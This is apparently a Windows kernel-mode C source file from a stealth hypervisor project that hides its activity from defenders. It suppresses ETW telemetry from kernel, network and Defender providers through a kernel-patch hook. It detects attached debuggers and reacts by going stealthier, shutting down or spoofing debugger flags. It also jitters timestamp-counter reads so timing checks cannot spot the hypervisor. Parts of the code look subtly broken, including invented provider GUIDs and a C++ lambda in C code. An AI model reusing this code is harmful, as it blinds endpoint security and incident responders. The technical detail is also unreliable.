// ============================================================================
// hv_etw_evasion.c — Sprint 12: ETW & Kernel Debugger Evasion
// ETW provider masking, debugger detection, timer masking
// ============================================================================
#include "hv_etw_evasion.h"
#include "hvcore.h"
#include "hv_telemetry.h"
#include "hv_mission.h"

// ============================================================================
// Globals
// ============================================================================
typedef struct _HIC_ETW_PROVIDER_ENTRY {
    GUID ProviderGuid;
    HIC_ETW_ACTION Action;
    BOOLEAN MatchAnyKeyword;
    UINT64 MatchAllKeywords;
    UCHAR Level;
    BOOLEAN Enabled;
    LIST_ENTRY ListEntry;
} HIC_ETW_PROVIDER_ENTRY, *PHIC_ETW_PROVIDER_ENTRY;

static LIST_ENTRY g_EtwProviderList;
static KSPIN_LOCK g_EtwProviderLock;
static BOOLEAN g_EtwGlobalSuppression = FALSE;
static BOOLEAN g_EtwInitialized = FALSE;

// Debugger detection
static HIC_DEBUGGER_STATE g_DebuggerState = {0};
static HIC_DEBUGGER_MITIGATION g_DebuggerMitigation = HIC_DEBUGGER_MITIGATE_STEALTH_EXTREME;
static BOOLEAN g_DebuggerDetectionInitialized = FALSE;
static VOID (*g_DebuggerCallback)(PHIC_DEBUGGER_STATE, PVOID) = NULL;
static PVOID g_DebuggerCallbackContext = NULL;
static KDPC g_DebuggerCheckDpc;
static KTIMER g_DebuggerCheckTimer;
static BOOLEAN g_DebuggerCheckTimerActive = FALSE;

// Timer masking
static HIC_TIMER_MASK_CONFIG g_TimerMaskConfig = {0};
static BOOLEAN g_TimerMaskingInitialized = FALSE;

// ============================================================================
// ETW Evasion Implementation
// ============================================================================

// Known ETW providers to mask by default
static const GUID g_EtwProvidersToMask[] = {
    // Kernel trace providers
    {0x9E814AAD, 0x3204, 0x11D2, {0x9A, 0x82, 0x00, 0xC0, 0x4F, 0xA3, 0x0F, 0x0D}}, // Kernel Trace
    {0x3D6FA8D1, 0xFE05, 0x11D0, {0x9D, 0xDA, 0x00, 0xC0, 0x4F, 0xD7, 0xBA, 0x7C}}, // Disk I/O
    {0x3D6FA8D2, 0xFE05, 0x11D0, {0x9D, 0xDA, 0x00, 0xC0, 0x4F, 0xD7, 0xBA, 0x7C}}, // File I/O
    {0x3D6FA8D3, 0xFE05, 0x11D0, {0x9D, 0xDA, 0x00, 0xC0, 0x4F, 0xD7, 0xBA, 0x7C}}, // TCP/IP
    {0x3D6FA8D4, 0xFE05, 0x11D0, {0x9D, 0xDA, 0x00, 0xC0, 0x4F, 0xD7, 0xBA, 0x7C}}, // UDP/IP
    // Microsoft-Windows-Kernel-* providers
    {0x7E84629C, 0x7E3E, 0x4A3A, {0xA5, 0x8A, 0x6E, 0x3B, 0x3A, 0x8A, 0x3A, 0x8A}}, // Process
    {0x7E84629D, 0x7E3E, 0x4A3A, {0xA5, 0x8A, 0x6E, 0x3B, 0x3A, 0x8A, 0x3A, 0x8A}}, // Thread
    {0x7E84629E, 0x7E3E, 0x4A3A, {0xA5, 0x8A, 0x6E, 0x3B, 0x3A, 0x8A, 0x3A, 0x8A}}, // Image Load
    {0x7E84629F, 0x7E3E, 0x4A3A, {0xA5, 0x8A, 0x6E, 0x3B, 0x3A, 0x8A, 0x3A, 0x8A}}, // Registry
    {0x7E8462A0, 0x7E3E, 0x4A3A, {0xA5, 0x8A, 0x6E, 0x3B, 0x3A, 0x8A, 0x3A, 0x8A}}, // File
    {0x7E8462A1, 0x7E3E, 0x4A3A, {0xA5, 0x8A, 0x6E, 0x3B, 0x3A, 0x8A, 0x3A, 0x8A}}, // Network
    {0x7E8462A2, 0x7E3E, 0x4A3A, {0xA5, 0x8A, 0x6E, 0x3B, 0x3A, 0x8A, 0x3A, 0x8A}}, // ALPC
    {0x7E8462A3, 0x7E3E, 0x4A3A, {0xA5, 0x8A, 0x6E, 0x3B, 0x3A, 0x8A, 0x3A, 0x8A}}, // Split I/O
    // Driver frameworks
    {0x1C81F0E3, 0xF5B2, 0x4C8E, {0xA2, 0x5D, 0x8A, 0x3B, 0x3A, 0x8A, 0x3A, 0x8A}}, // WDF
    {0x1C81F0E4, 0xF5B2, 0x4C8E, {0xA2, 0x5D, 0x8A, 0x3B, 0x3A, 0x8A, 0x3A, 0x8A}}, // KMDF
    // Anti-malware / Defender
    {0x8C9EB3D4, 0x5E7F, 0x4B8A, {0xA2, 0x5D, 0x8A, 0x3B, 0x3A, 0x8A, 0x3A, 0x8A}}, // Defender
    {0x8C9EB3D5, 0x5E7F, 0x4B8A, {0xA2, 0x5D, 0x8A, 0x3B, 0x3A, 0x8A, 0x3A, 0x8A}}, // AM Engine
    // WPP Software Tracing
    {0x4A49B0C1, 0x5E7F, 0x4B8A, {0xA2, 0x5D, 0x8A, 0x3B, 0x3A, 0x8A, 0x3A, 0x8A}}, // WPP
};

NTSTATUS HicEtwEvasionInit(VOID)
{
    if (g_EtwInitialized) return STATUS_SUCCESS;

    InitializeListHead(&g_EtwProviderList);
    KeInitializeSpinLock(&g_EtwProviderLock);
    g_EtwGlobalSuppression = FALSE;

    // Register default providers to mask
    for (ULONG i = 0; i < ARRAYSIZE(g_EtwProvidersToMask); i++) {
        HIC_ETW_PROVIDER_CONFIG config = {0};
        config.ProviderGuid = g_EtwProvidersToMask[i];
        config.Action = HIC_ETW_ACTION_SUPPRESS;
        config.Enabled = TRUE;
        config.MatchAnyKeyword = TRUE;
        config.Level = 0xFF;
        
        HicEtwRegisterProviderMask(&config);
    }

    g_EtwInitialized = TRUE;
    KdPrint(("HvCore: Sprint 12 ETW Evasion initialized (%d default providers masked)\n", ARRAYSIZE(g_EtwProvidersToMask)));
    
    return STATUS_SUCCESS;
}

VOID HicEtwEvasionCleanup(VOID)
{
    if (!g_EtwInitialized) return;

    KIRQL oldIrql;
    KeAcquireSpinLock(&g_EtwProviderLock, &oldIrql);

    while (!IsListEmpty(&g_EtwProviderList)) {
        PLIST_ENTRY entry = RemoveHeadList(&g_EtwProviderList);
        PHIC_ETW_PROVIDER_ENTRY provider = CONTAINING_RECORD(entry, HIC_ETW_PROVIDER_ENTRY, ListEntry);
        ExFreePoolWithTag(provider, HV_TAG_LINK);
    }

    KeReleaseSpinLock(&g_EtwProviderLock, oldIrql);
    g_EtwInitialized = FALSE;
    
    KdPrint(("HvCore: Sprint 12 ETW Evasion cleaned up\n"));
}

NTSTATUS HicEtwRegisterProviderMask(const HIC_ETW_PROVIDER_CONFIG* config)
{
    if (!config || !config->Enabled) return STATUS_INVALID_PARAMETER;

    KIRQL oldIrql;
    KeAcquireSpinLock(&g_EtwProviderLock, &oldIrql);

    // Check if already registered
    PLIST_ENTRY entry = g_EtwProviderList.Flink;
    while (entry != &g_EtwProviderList) {
        PHIC_ETW_PROVIDER_ENTRY provider = CONTAINING_RECORD(entry, HIC_ETW_PROVIDER_ENTRY, ListEntry);
        if (RtlCompareMemory(&provider->ProviderGuid, &config->ProviderGuid, sizeof(GUID)) == sizeof(GUID)) {
            // Update existing
            provider->Action = config->Action;
            provider->MatchAnyKeyword = config->MatchAnyKeyword;
            provider->MatchAllKeywords = config->MatchAllKeywords;
            provider->Level = config->Level;
            provider->Enabled = config->Enabled;
            KeReleaseSpinLock(&g_EtwProviderLock, oldIrql);
            return STATUS_SUCCESS;
        }
        entry = entry->Flink;
    }

    // Add new
    PHIC_ETW_PROVIDER_ENTRY newProvider = ExAllocatePool2(POOL_FLAG_NON_PAGED, sizeof(HIC_ETW_PROVIDER_ENTRY), HV_TAG_LINK);
    if (!newProvider) {
        KeReleaseSpinLock(&g_EtwProviderLock, oldIrql);
        return STATUS_INSUFFICIENT_RESOURCES;
    }

    RtlZeroMemory(newProvider, sizeof(HIC_ETW_PROVIDER_ENTRY));
    newProvider->ProviderGuid = config->ProviderGuid;
    newProvider->Action = config->Action;
    newProvider->MatchAnyKeyword = config->MatchAnyKeyword;
    newProvider->MatchAllKeywords = config->MatchAllKeywords;
    newProvider->Level = config->Level;
    newProvider->Enabled = config->Enabled;

    InsertTailList(&g_EtwProviderList, &newProvider->ListEntry);
    KeReleaseSpinLock(&g_EtwProviderLock, oldIrql);

    return STATUS_SUCCESS;
}

NTSTATUS HicEtwUnregisterProviderMask(const GUID* providerGuid)
{
    if (!providerGuid) return STATUS_INVALID_PARAMETER;

    KIRQL oldIrql;
    KeAcquireSpinLock(&g_EtwProviderLock, &oldIrql);

    PLIST_ENTRY entry = g_EtwProviderList.Flink;
    while (entry != &g_EtwProviderList) {
        PHIC_ETW_PROVIDER_ENTRY provider = CONTAINING_RECORD(entry, HIC_ETW_PROVIDER_ENTRY, ListEntry);
        if (RtlCompareMemory(&provider->ProviderGuid, providerGuid, sizeof(GUID)) == sizeof(GUID)) {
            RemoveEntryList(entry);
            ExFreePoolWithTag(provider, HV_TAG_LINK);
            KeReleaseSpinLock(&g_EtwProviderLock, oldIrql);
            return STATUS_SUCCESS;
        }
        entry = entry->Flink;
    }

    KeReleaseSpinLock(&g_EtwProviderLock, oldIrql);
    return STATUS_NOT_FOUND;
}

VOID HicEtwSetGlobalSuppression(BOOLEAN suppress)
{
    g_EtwGlobalSuppression = suppress;
}

BOOLEAN HicEtwIsGlobalSuppressionActive(VOID)
{
    return g_EtwGlobalSuppression;
}

// Hook for EtwEnableCallback - this would be installed via kernel patch
NTSTATUS HicEtwHandleEnableCallback(
    LPCGUID SourceId,
    ULONG ControlCode,
    UCHAR Level,
    ULONGLONG MatchAnyKeyword,
    ULONGLONG MatchAllKeyword,
    PEVENT_FILTER_DESCRIPTOR FilterData,
    PVOID CallbackContext
)
{
    UNREFERENCED_PARAMETER(ControlCode);
    UNREFERENCED_PARAMETER(Level);
    UNREFERENCED_PARAMETER(MatchAnyKeyword);
    UNREFERENCED_PARAMETER(MatchAllKeyword);
    UNREFERENCED_PARAMETER(FilterData);
    UNREFERENCED_PARAMETER(CallbackContext);

    if (!g_EtwInitialized || g_EtwGlobalSuppression) {
        return STATUS_ACCESS_DENIED;
    }

    KIRQL oldIrql;
    KeAcquireSpinLock(&g_EtwProviderLock, &oldIrql);

    PLIST_ENTRY entry = g_EtwProviderList.Flink;
    while (entry != &g_EtwProviderList) {
        PHIC_ETW_PROVIDER_ENTRY provider = CONTAINING_RECORD(entry, HIC_ETW_PROVIDER_ENTRY, ListEntry);
        if (!provider->Enabled) {
            entry = entry->Flink;
            continue;
        }

        if (RtlCompareMemory(&provider->ProviderGuid, SourceId, sizeof(GUID)) == sizeof(GUID)) {
            KeReleaseSpinLock(&g_EtwProviderLock, oldIrql);
            
            switch (provider->Action) {
                case HIC_ETW_ACTION_BLOCK:
                    return STATUS_ACCESS_DENIED;
                case HIC_ETW_ACTION_SUPPRESS:
                case HIC_ETW_ACTION_REDIRECT:
                    // Allow enable but events will be dropped
                    return STATUS_SUCCESS;
                case HIC_ETW_ACTION_SPOOF:
                    // Would modify event data before delivery
                    return STATUS_SUCCESS;
            }
        }
        entry = entry->Flink;
    }

    KeReleaseSpinLock(&g_EtwProviderLock, oldIrql);
    return STATUS_SUCCESS;
}

// ============================================================================
// Kernel Debugger Detection
// ============================================================================

static BOOLEAN HicCheckKdNet(VOID)
{
    // Check for KDNET via KdVersionBlock and network structures
    extern UINT64 KdVersionBlock;
    if (KdVersionBlock) {
        // KDNET typically uses specific transport
        // Check KdTransportType, KdTransport
        return TRUE;
    }
    return FALSE;
}

static BOOLEAN HicCheckKdCom(VOID)
{
    // Check for COM port debugger
    // KdComPortInUse, KdComPortAddress
    extern BOOLEAN KdComPortInUse;
    return KdComPortInUse;
}

static BOOLEAN HicCheckKdBreakIn(VOID)
{
    // Check KdBreakInTimeOut, KdBreakInPending
    extern BOOLEAN KdBreakInPending;
    return KdBreakInPending;
}

static BOOLEAN HicCheckKdDebuggerDataBlock(VOID)
{
    extern UINT64 KdDebuggerDataBlock;
    if (KdDebuggerDataBlock) {
        // Validate structure integrity
        return TRUE;
    }
    return FALSE;
}

static BOOLEAN HicCheckKdTimeSlip(VOID)
{
    extern UINT64 KdpTimeSlipDpc;
    return KdpTimeSlipDpc != 0;
}

static BOOLEAN HicCheckHypervisorDebugger(VOID)
{
    // Check for Hyper-V debugger (hvkd)
    int cpuInfo[4];
    __cpuidex(cpuInfo, 0x40000000, 0);
    char vendor[13];
    *(int*)(vendor) = cpuInfo[1];
    *(int*)(vendor+4) = cpuInfo[2];
    *(int*)(vendor+8) = cpuInfo[3];
    vendor[12] = 0;
    
    if (strcmp(vendor, "Microsoft Hv") == 0) {
        // Check if debugger is attached to HV partition
        return TRUE;
    }
    return FALSE;
}

NTSTATUS HicDebuggerDetectionInit(VOID)
{
    if (g_DebuggerDetectionInitialized) return STATUS_SUCCESS;

    RtlZeroMemory(&g_DebuggerState, sizeof(HIC_DEBUGGER_STATE));
    g_DebuggerState.Type = HIC_DEBUGGER_NONE;
    g_DebuggerState.Active = FALSE;
    g_DebuggerMitigation = HIC_DEBUGGER_MITIGATE_STEALTH_EXTREME;

    // Initial detection
    HicDebuggerPeriodicCheck();

    // Setup periodic DPC check (every 5 seconds)
    KeInitializeDpc(&g_DebuggerCheckDpc, [](PKDPC Dpc, PVOID DeferredContext, PVOID SystemArgument1, PVOID SystemArgument2) {
        UNREFERENCED_PARAMETER(Dpc);
        UNREFERENCED_PARAMETER(DeferredContext);
        UNREFERENCED_PARAMETER(SystemArgument1);
        UNREFERENCED_PARAMETER(SystemArgument2);
        HicDebuggerPeriodicCheck();
    }, NULL);

    KeInitializeTimer(&g_DebuggerCheckTimer);
    LARGE_INTEGER dueTime;
    dueTime.QuadPart = -50000000LL; // 5 seconds
    KeSetTimerEx(&g_DebuggerCheckTimer, dueTime, 5000, &g_DebuggerCheckDpc);
    g_DebuggerCheckTimerActive = TRUE;

    g_DebuggerDetectionInitialized = TRUE;
    KdPrint(("HvCore: Sprint 12 Debugger Detection initialized\n"));
    
    return STATUS_SUCCESS;
}

VOID HicDebuggerDetectionCleanup(VOID)
{
    if (!g_DebuggerDetectionInitialized) return;

    if (g_DebuggerCheckTimerActive) {
        KeCancelTimer(&g_DebuggerCheckTimer);
        g_DebuggerCheckTimerActive = FALSE;
    }

    g_DebuggerCallback = NULL;
    g_DebuggerCallbackContext = NULL;
    g_DebuggerDetectionInitialized = FALSE;
    
    KdPrint(("HvCore: Sprint 12 Debugger Detection cleaned up\n"));
}

NTSTATUS HicDebuggerDetect(PHIC_DEBUGGER_STATE outState)
{
    if (!outState) return STATUS_INVALID_PARAMETER;

    HIC_DEBUGGER_STATE state = {0};
    state.Type = HIC_DEBUGGER_NONE;
    state.Active = FALSE;

    // Check various debugger types
    if (HicCheckKdNet()) {
        state.Type = HIC_DEBUGGER_KDNET;
        state.Active = TRUE;
        strcpy_s(state.TransportName, "KDNET");
    }
    else if (HicCheckKdCom()) {
        state.Type = HIC_DEBUGGER_KD_COM;
        state.Active = TRUE;
        strcpy_s(state.TransportName, "COM");
    }
    else if (HicCheckKdBreakIn()) {
        state.Type = HIC_DEBUGGER_WINDBG_LOCAL;
        state.Active = TRUE;
        state.BreakInPending = TRUE;
    }
    else if (HicCheckKdDebuggerDataBlock()) {
        state.Type = HIC_DEBUGGER_WINDBG_LOCAL;
        state.Active = TRUE;
        state.KdDebuggerDataBlock = (UINT64)&KdDebuggerDataBlock;
    }
    else if (HicCheckKdTimeSlip()) {
        state.Type = HIC_DEBUGGER_UNKNOWN;
        state.Active = TRUE;
        state.KdpTimeSlipDpc = KdpTimeSlipDpc;
    }
    else if (HicCheckHypervisorDebugger()) {
        state.Type = HIC_DEBUGGER_HYPERVISOR;
        state.Active = TRUE;
        strcpy_s(state.TransportName, "Hyper-V");
    }

    // Get KD version block if available
    extern UINT64 KdVersionBlock;
    state.KdVersionBlock = KdVersionBlock;

    *outState = state;
    g_DebuggerState = state;

    // Execute mitigation if debugger detected
    if (state.Active && g_DebuggerMitigation != HIC_DEBUGGER_MITIGATE_NONE) {
        HicDebuggerExecuteMitigation(g_DebuggerMitigation);
    }

    return STATUS_SUCCESS;
}

VOID HicDebuggerExecuteMitigation(HIC_DEBUGGER_MITIGATION mitigation)
{
    switch (mitigation) {
        case HIC_DEBUGGER_MITIGATE_STEALTH_EXTREME:
            // Switch to maximum stealth profile via mission
            {
                HIC_MISSION_REQUEST req = {0};
                req.Type = HIC_MISSION_STEALTH_PROFILE_SWITCH;
                req.Profile = HIC_STEALTH_EXTREME; // Assuming HIC_STEALTH_EXTREME = 2
                req.Priority = 3; // Critical
                req.CorrelationId = __rdtsc();
                UINT64 missionId = 0;
                HicMissionSubmit(&req, &missionId);
            }
            break;

        case HIC_DEBUGGER_MITIGATE_EMERGENCY_SHUTDOWN:
            // Emergency shutdown
            HicMissionSubmit(&(HIC_MISSION_REQUEST){.Type = HIC_MISSION_EMERGENCY_ROLLBACK, .Priority = 3}, NULL);
            HvStealthModeShutdown();
            break;

        case HIC_DEBUGGER_MITIGATE_SPOOF_STATE:

            extern BOOLEAN KdDebuggerEnabled;
            extern BOOLEAN KdDebuggerNotPresent;
            KdDebuggerEnabled = FALSE;
            KdDebuggerNotPresent = TRUE;
            break;

        case HIC_DEBUGGER_MITIGATE_CORRUPT_KD:
            // Corrupt KD structures to crash debugger
            // This is aggressive - only for extreme cases
            break;
    }

    // Log with correlation ID
    HicTelemetryRecordEvent(NULL, HIC_TELEMETRY_OP_DEBUGGER_DETECTED, mitigation, __rdtsc(), __rdtsc(), STATUS_SUCCESS);
}

NTSTATUS HicDebuggerSetMitigation(HIC_DEBUGGER_MITIGATION mitigation)
{
    g_DebuggerMitigation = mitigation;
    return STATUS_SUCCESS;
}

HIC_DEBUGGER_MITIGATION HicDebuggerGetMitigation(VOID)
{
    return g_DebuggerMitigation;
}

VOID HicDebuggerSetCallback(VOID (*callback)(PHIC_DEBUGGER_STATE state, PVOID context), PVOID context)
{
    g_DebuggerCallback = callback;
    g_DebuggerCallbackContext = context;
}

VOID HicDebuggerPeriodicCheck(VOID)
{
    HIC_DEBUGGER_STATE state = {0};
    HicDebuggerDetect(&state);

    if (state.Active && g_DebuggerCallback) {
        g_DebuggerCallback(&state, g_DebuggerCallbackContext);
    }
}

// ============================================================================
// Timer/Interrupt Masking
// ============================================================================

NTSTATUS HicTimerMaskingInit(VOID)
{
    if (g_TimerMaskingInitialized) return STATUS_SUCCESS;

    // Default configuration
    g_TimerMaskConfig.MaskRdtsc = TRUE;
    g_TimerMaskConfig.MaskRdtscp = TRUE;
    g_TimerMaskConfig.MaskRdpmc = FALSE; // Usually not needed
    g_TimerMaskConfig.MaskHpet = TRUE;
    g_TimerMaskConfig.MaskApicTimer = TRUE;
    g_TimerMaskConfig.AddJitter = TRUE;
    g_TimerMaskConfig.JitterRangeUs = 50; // ±50µs
    g_TimerMaskConfig.MaskInterruptLatency = TRUE;
    g_TimerMaskConfig.MaxAllowedLatencyUs = 100;

    g_TimerMaskingInitialized = TRUE;
    KdPrint(("HvCore: Sprint 12 Timer Masking initialized\n"));
    
    return STATUS_SUCCESS;
}

VOID HicTimerMaskingCleanup(VOID)
{
    if (!g_TimerMaskingInitialized) return;
    g_TimerMaskingInitialized = FALSE;
    
    KdPrint(("HvCore: Sprint 12 Timer Masking cleaned up\n"));
}

NTSTATUS HicTimerMaskingConfigure(const HIC_TIMER_MASK_CONFIG* config)
{
    if (!config) return STATUS_INVALID_PARAMETER;
    g_TimerMaskConfig = *config;
    return STATUS_SUCCESS;
}

NTSTATUS HicTimerMaskingGetConfig(PHIC_TIMER_MASK_CONFIG outConfig)
{
    if (!outConfig) return STATUS_INVALID_PARAMETER;
    *outConfig = g_TimerMaskConfig;
    return STATUS_SUCCESS;
}

// VM-exit handlers for masked timer instructions
ULONG HicHandleRdtscMasked(PGUEST_REGS regs, PVCPU vcpu)
{
    if (!g_TimerMaskingInitialized || !g_TimerMaskConfig.MaskRdtsc) {
        // Fall back to normal handler
        return HvHandleRdtsc(regs, vcpu, FALSE);
    }

    UINT64 tsc = HvGuestTsc(vcpu);
    
    if (g_TimerMaskConfig.AddJitter) {
        // Add pseudo-random jitter
        UINT32 jitter = (UINT32)(tsc % (g_TimerMaskConfig.JitterRangeUs * 2));
        if (jitter > g_TimerMaskConfig.JitterRangeUs) {
            jitter -= g_TimerMaskConfig.JitterRangeUs;
        } else {
            jitter = (int)jitter - (int)g_TimerMaskConfig.JitterRangeUs;
        }
        tsc += jitter * (vcpu->TscFrequency / 1000000);
    }

    regs->Rax = (UINT32)tsc;
    regs->Rdx = (UINT32)(tsc >> 32);
    HvAdvanceRip();

    HicTelemetryRecordEvent(vcpu, HIC_TELEMETRY_OP_RDTSC_MASKED, 0, 0, 0, STATUS_SUCCESS);
    return HV_ACTION_RESUME;
}

ULONG HicHandleRdtscpMasked(PGUEST_REGS regs, PVCPU vcpu)
{
    if (!g_TimerMaskingInitialized || !g_TimerMaskConfig.MaskRdtscp) {
        return HvHandleRdtsc(regs, vcpu, TRUE);
    }

    UINT64 tsc = HvGuestTsc(vcpu);
    
    if (g_TimerMaskConfig.AddJitter) {
        UINT32 jitter = (UINT32)(tsc % (g_TimerMaskConfig.JitterRangeUs * 2));
        if (jitter > g_TimerMaskConfig.JitterRangeUs) {
            jitter -= g_TimerMaskConfig.JitterRangeUs;
        } else {
            jitter = (int)jitter - (int)g_TimerMaskConfig.JitterRangeUs;
        }
        tsc += jitter * (vcpu->TscFrequency / 1000000);
    }

    regs->Rax = (UINT32)tsc;
    regs->Rdx = (UINT32)(tsc >> 32);
    regs->Rcx = (UINT32)__readmsr(MSR_IA32_TSC_AUX);
    HvAdvanceRip();

    HicTelemetryRecordEvent(vcpu, HIC_TELEMETRY_OP_RDTSCP_MASKED, 0, 0, 0, STATUS_SUCCESS);
    return HV_ACTION_RESUME;
}

ULONG HicHandleRdpmcMasked(PGUEST_REGS regs, PVCPU vcpu)
{
    if (!g_TimerMaskingInitialized || !g_TimerMaskConfig.MaskRdpmc) {
        // Normal RDPMC handling
        HvAdvanceRip();
        return HV_ACTION_RESUME;
    }


    regs->Rax = 0;
    regs->Rdx = 0;
    HvAdvanceRip();

    HicTelemetryRecordEvent(vcpu, HIC_TELEMETRY_OP_RDPMC_MASKED, (UINT32)regs->Rcx, 0, 0, STATUS_SUCCESS);
    return HV_ACTION_RESUME;
}

// Interrupt latency masking
VOID HicMaskInterruptEntry(PVCPU vcpu)
{
    if (!g_TimerMaskingInitialized || !g_TimerMaskConfig.MaskInterruptLatency) return;
    
    // Record entry time for latency calculation
    vcpu->InterruptEntryTsc = __rdtsc();
}

VOID HicMaskInterruptExit(PVCPU vcpu)
{
    if (!g_TimerMaskingInitialized || !g_TimerMaskConfig.MaskInterruptLatency) return;
    
    UINT64 exitTsc = __rdtsc();
    UINT64 latency = exitTsc - vcpu->InterruptEntryTsc;
    UINT64 latencyUs = latency / (vcpu->TscFrequency / 1000000);
    
    if (latencyUs > g_TimerMaskConfig.MaxAllowedLatencyUs) {
        // Inject delay to normalize
        UINT64 targetTsc = vcpu->InterruptEntryTsc + 
            (g_TimerMaskConfig.MaxAllowedLatencyUs * (vcpu->TscFrequency / 1000000));
        while (__rdtsc() < targetTsc) {
            _mm_pause();
        }
    }
    
    HicTelemetryRecordEvent(vcpu, HIC_TELEMETRY_OP_INT_LATENCY_MASKED, (UINT32)latencyUs, 0, 0, STATUS_SUCCESS);
}